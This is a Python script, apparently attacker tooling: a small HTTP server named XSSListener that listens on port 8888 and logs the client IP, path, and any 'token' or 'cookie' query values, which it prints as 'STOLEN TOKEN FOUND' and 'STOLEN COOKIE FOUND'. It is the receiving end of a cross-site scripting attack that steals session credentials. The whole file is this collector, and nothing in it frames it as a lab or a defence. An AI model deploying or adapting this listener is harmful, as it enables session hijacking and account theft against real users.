from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

class XSSListener(BaseHTTPRequestHandler):
    def do_GET(self):
        # Parse the incoming URL and query parameters
        parsed_path = urlparse(self.path)
        query_params = parse_qs(parsed_path.query)
        
        print(f"\n[+] Incoming connection from: {self.client_address[0]}")
        print(f"[+] Path: {parsed_path.path}")
        
        # Look for our stolen data
        if 'token' in query_params:
            print(f"[!!!] STOLEN TOKEN FOUND: {query_params['token'][0]}")
        if 'cookie' in query_params:
            print(f"[!!!] STOLEN COOKIE FOUND: {query_params['cookie'][0]}")
        
        # Send a blank 200 OK response back to the browser
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(b"OK")

if __name__ == '__main__':
    port = 8888
    server = HTTPServer(('0.0.0.0', port), XSSListener)
    print(f"[*] Listening on port {port}...")
    print(f"[*] Waiting for incoming connections...")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Shutting down server.")
        server.server_close()
